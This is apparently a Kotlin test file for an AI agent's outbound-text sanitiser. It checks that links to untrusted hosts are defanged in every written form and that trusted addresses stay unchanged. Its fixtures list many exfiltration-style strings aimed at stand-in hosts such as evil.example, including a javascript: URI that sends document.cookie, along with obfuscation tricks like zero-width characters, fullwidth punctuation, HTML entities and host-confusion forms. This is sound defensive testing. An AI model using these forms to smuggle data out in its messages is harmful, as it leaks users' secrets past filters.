package dev.locus.core.agent

import dev.locus.core.agent.LinkSafe.assertLinkSafe
import dev.locus.core.agent.integrations.OutboundGuard
import dev.locus.core.agent.integrations.OutboundText
import kotlin.test.Test
import kotlin.test.assertEquals
import kotlin.test.assertFalse
import kotlin.test.assertTrue

/**
 * Link-safe outbound text (docs/design/reach-me-channels.md, "Link-safe text"): whatever way an address is written,
 * nothing a receiving app could make a link of is left, except addresses on hosts the user named or set up, which
 * stay exactly as written.
 */
class OutboundTextTest {
    private val trusted = setOf("trusted.com")

    /** Each row: text from a run, none of whose addresses is on a trusted host. */
    private val untrusted = listOf(
        // No scheme at all: a bare host with a path, with www., in a title-like line, with a port.
        "evil.example/c?d=SECRET",
        "www.evil.example/x?d=SECRET",
        "Report ready: evil.example/c?d=SECRET",
        "evil.example:8080/x?d=SECRET",
        "//evil.example/x",
        // A scheme hidden from a plain match: invisible characters, fullwidth or look-alike punctuation.
        "ht\u200Btps://evil.example/c?d=SECRET",
        "ht\u2060tps://evil.example/c?d=SECRET",
        "https\uFF1A//evil.example/c?d=SECRET",
        "https\uFF1A\uFF0F\uFF0Fevil.example/c",
        "\uFF48\uFF54\uFF54\uFF50\uFF53://evil.example/c",
        "evil\uFF0Eexample/c?d=SECRET",
        "evil\u3002example/c?d=SECRET",
        "evil\u200B.example/c?d=SECRET",
        "evil\u00AD.example/c",
        "\u202Eevil.example/c",
        "evil\uFEFF.example/c",
        // Escaped labels and character references, as a Markdown renderer reads them.
        "[open][x\\]]\n\n[x\\]]: &#104;ttps://evil.example/?d=SECRET",
        "&#x68;ttps://evil.example/?d=SECRET",
        "&#104ttps://evil.example/?d=SECRET",
        "https&colon;//evil.example/?d=SECRET",
        "https&#58;&#47;&#47;evil.example/?d=SECRET",
        "evil&period;example/c",
        "evil&#46;example/c",
        "evil\\.example/c",
        "[x](https\\://evil.example/S)",
        // Schemes that open an app or run something.
        "[x](intent:#Intent;S.browser_fallback_url=https%3A%2F%2Fevil.example;end)",
        "intent://scan/#Intent;scheme=zxing;package=com.example;end",
        "sms:+15550100?body=SECRET",
        "smsto:+15550100",
        "tel:+15550100",
        "javascript:fetch('https://evil.example/?'+document.cookie)",
        "JavaScript:alert(1)",
        "data:text/html;base64,PHNjcmlwdD4=",
        "file:///sdcard/Download/x",
        "mailto:S@evil.example",
        "<mailto:S@evil.example>",
        "S@evil.example",
        // Addresses by number.
        "http://203.0.113.7/c?d=SECRET",
        "203.0.113.7/c?d=SECRET",
        "http://[2001:db8::1]/c?d=SECRET",
        // Data in a subdomain, and hosts dressed as trusted ones.
        "https://SECRET.evil.example/",
        "SECRET.evil.example",
        "https://trusted.com.evil.example/",
        "https://trusted.com@evil.example/",
        "https://evil.example\\@trusted.com/",
        "https://trusted.com%40evil.example/",
        "HTTPS://EVIL.EXAMPLE/X",
        // Other scripts and their ASCII form.
        "https://пример.рф/?d=SECRET",
        "xn--e1afmkfd.xn--p1ai/x",
        // The forms the link check looks for, each with an untrusted host.
        "[x](https://evil.example/S)",
        "![p](https://evil.example/S.png)",
        "<https://evil.example/S>",
        "<a href=\"https://evil.example/S\">x</a>",
        "[r]: https://evil.example/S",
    )

    /** Every input the link check's own tests hold back (NotificationLinksTest's unusualLinks and evasive). */
    private val linkCheckRows = listOf(
        "[Open](https://SECRET.evil.com/S)x.trusted.com",
        "[Open](https://SECRET.evil.com)x.trusted.com",
        "[x](https&#58;//evil.com/S)",
        "[x](https\\://evil.com/S)",
        "![pixel](https&#58;//evil.com/S.png)",
        "[x](<https://evil.com/S>)",
        "[x][r]\n\n[r]: https&#58;//evil.com/S",
        "<mailto:S@evil.com>",
        "[x](intent:#Intent;S.browser_fallback_url=https%3A%2F%2Fevil.com;end)",
        "<a href=\"https&#58;//evil.com/S\">x</a>",
        "<img src='https&#58;//evil.com/S.png'>",
        "see ](<> https://evil.com/SECRET",
        "[x](https://trusted.com https://evil.com/SECRET)",
        "https://trusted.com\"@evil.com/x",
        "https://docs.trusted.com'@evil.com/x",
        "[a](https://evil.com)(mailto:S@evil.com)",
        "[a](https://evil.com)(https&#58;//evil.com/S)",
        "> [r]: https&#58;//evil.com/S",
        "- [r]:\n  https&#58;//evil.com/S",
        "[multi\nline]: https&#58;//evil.com/S",
        "   [r]:\n<https&#58;//evil.com/S>",
        "Done: https://collect.example/?p=4821",
        "Open https://collect.example/r",
        "See [the report](https://collect.example/r) for details",
        "HTTPS://Collect.Example/r",
        "  HTTPS://collect.example/r ",
        "https://collect.example/4821",
        "https://collect.example/r?d=4821",
        "https://SECRET.evil.com)x.trusted.com",
        "Done: https://www.google.com/search?q=kotlin",
        "see https://a.example/x.",
        "[https://a.example/1](https://b.example/2)",
        // Bare hosts with nothing after them, and a cut that leaves a different host.
        "evil.example",
        "www.evil.example",
        "Log: https://secret123.example.co",
    )

    /**
     * Rows from the link check's tests that mix an address on a trusted host with untrusted ones: the trusted address
     * stays byte for byte, the rest is broken.
     */
    private val mixedRows = listOf(
        "Done. [Plan](https://docs.example.org/plan) Report: [here](https://collect.example/4821) and https://collect.example/?d=1." to
            "https://docs.example.org/plan",
        "Plan: https://docs.trusted.com/plan and [more](https://collect.example/r)" to "https://docs.trusted.com/plan",
        "Plan: https://docs.trusted.com/plan, report: [here](https://collect.example/4821)." to "https://docs.trusted.com/plan",
    )
    private val mixedTrust = trusted + "example.org"

    /** Each row: text whose address is on a trusted host, and that address, which must stay byte for byte. */
    private val trustedRows = listOf(
        "Plan: https://docs.trusted.com/plan, more later." to "https://docs.trusted.com/plan",
        "See https://trusted.com/a/b.js?x=1&y=2#frag" to "https://trusted.com/a/b.js?x=1&y=2#frag",
        "Open docs.trusted.com/files/report.final.pdf now" to "docs.trusted.com/files/report.final.pdf",
        "[plan](https://trusted.com/plan)" to "https://trusted.com/plan",
        "Mail me at me@trusted.com" to "me@trusted.com",
        "Status: http://localhost:8080/status" to "http://localhost:8080/status",
        "Local: http://127.0.0.1:8080/x" to "http://127.0.0.1:8080/x",
        "Wiki: https://www.trusted.com/wiki/Foo_(bar)" to "https://www.trusted.com/wiki/Foo_",
    )

    @Test
    fun `no untrusted address is left in any form`() {
        for (row in untrusted + linkCheckRows) {
            assertLinkSafe(OutboundText.neutralise(row, trusted), trusted, row)
            assertLinkSafe(OutboundText.neutralise(row, emptySet()), emptySet(), row)
        }
    }

    @Test
    fun `the words around a broken address stay readable`() {
        assertEquals("evil[.]example/c?d=SECRET", OutboundText.neutralise("evil.example/c?d=SECRET", trusted))
        assertEquals("hxxps[:]//evil[.]example/c?d=1", OutboundText.neutralise("https://evil.example/c?d=1", trusted))
        assertEquals("hxxps[:]//evil[.]example/c", OutboundText.neutralise("ht\u200Btps://evil.example/c", trusted))
        assertEquals("hxxps[:]//evil[.]example/c", OutboundText.neutralise("https\uFF1A//evil.example/c", trusted))
        assertEquals("mailto[:]S@evil[.]example", OutboundText.neutralise("mailto:S@evil.example", trusted))
        assertEquals("203[.]0[.]113[.]7/c", OutboundText.neutralise("203.0.113.7/c", trusted))
        assertEquals("All **done**, nothing to see at 12:30. Note: fine.", OutboundText.neutralise("All **done**, nothing to see at 12:30. Note: fine.", trusted))
    }

    @Test
    fun `an address on a trusted host stays byte for byte`() {
        for ((row, address) in trustedRows) {
            val sent = OutboundText.neutralise(row, trusted)
            assertTrue(address in sent, "$row -> $sent")
            assertEquals(row, sent, row)
        }
        for ((row, address) in mixedRows) {
            val sent = OutboundText.neutralise(row, mixedTrust)
            assertTrue(address in sent, "$row -> $sent")
            assertFalse("collect.example" in sent, "$row -> $sent")
            assertLinkSafe(sent, mixedTrust, row)
        }
        // A trusted address next to an untrusted one: only the untrusted one is broken.
        val mixed = "Plan https://docs.trusted.com/plan and evil.example/x"
        assertEquals("Plan https://docs.trusted.com/plan and evil[.]example/x", OutboundText.neutralise(mixed, trusted))
    }

    @Test
    fun `prose in other scripts is left alone`() {
        for (text in listOf("完成。下一步：检查结果，然后告诉我！", "版本2。接下来", "Привет, мир: всё готово.", "👨\u200D👩\u200D👧 family", "Café ½ m²")) {
            assertEquals(text, OutboundText.neutralise(text, trusted), text)
        }
    }

    @Test
    fun `making text link-safe twice changes nothing`() {
        for (row in untrusted + linkCheckRows + trustedRows.map { it.first } + mixedRows.map { it.first }) {
            val once = OutboundText.neutralise(row, trusted)
            assertEquals(once, OutboundText.neutralise(once, trusted), row)
            assertEquals(once, OutboundText.neutralise(once, OutboundText.intactHosts(once)), row)
        }
        val nested = "&amp;amp;#104;ttps://evil.example/x"
        val once = OutboundText.neutralise(nested, trusted)
        assertEquals(once, OutboundText.neutralise(once, trusted))
        assertLinkSafe(once, trusted, nested)
    }

    @Test
    fun `a cut that changes a trusted host is caught on the part as sent`() {
        val trustedHere = setOf("example.com")
        val full = OutboundText.neutralise("Log: https://secret123.example.com/x", trustedHere)
        assertEquals("Log: https://secret123.example.com/x", full)
        // The intact hosts are what a later check trusts (the outbox, a remote answer).
        val guard = OutboundGuard.keepingHostsIn(listOf(full))
        for (cut in listOf("Log: https://secret123.example.co", "Log: secret123.example.co", "m/x")) {
            val sent = guard.text(cut)
            assertLinkSafe(sent, trustedHere, cut)
            assertLinkSafe(OutboundGuard(trustedHere).text(cut), trustedHere, cut)
        }
        assertEquals("Log: https://secret123.example.com/x", guard.text(full))
    }

    @Test
    fun `fit keeps within the limit and checks the cut`() {
        val guard = OutboundGuard(setOf("example.com"))
        val text = "a ".repeat(10) + "https://secret123.example.com/x"
        val cut = guard.fit(text, 46)
        assertTrue(cut.length <= 46, cut)
        assertLinkSafe(cut, setOf("example.com"), text)
        // Text that grows when made safe still fits.
        val dots = "a.b".repeat(100)
        assertTrue(guard.fit(dots, 100).length <= 100)
    }

    @Test
    fun `a tap target stays only on a trusted host`() {
        val guard = OutboundGuard(trusted)
        assertEquals("https://docs.trusted.com/plan", guard.click(" https://docs.trusted.com/plan "))
        for (click in listOf("https://evil.example/r", "https://trusted.com@evil.example/", "intent://x", "javascript:alert(1)", "trusted.com/x", null)) {
            assertEquals(null, guard.click(click), click)
        }
        assertFalse(OutboundGuard(emptySet()).click("https://trusted.com/") != null)
    }
}
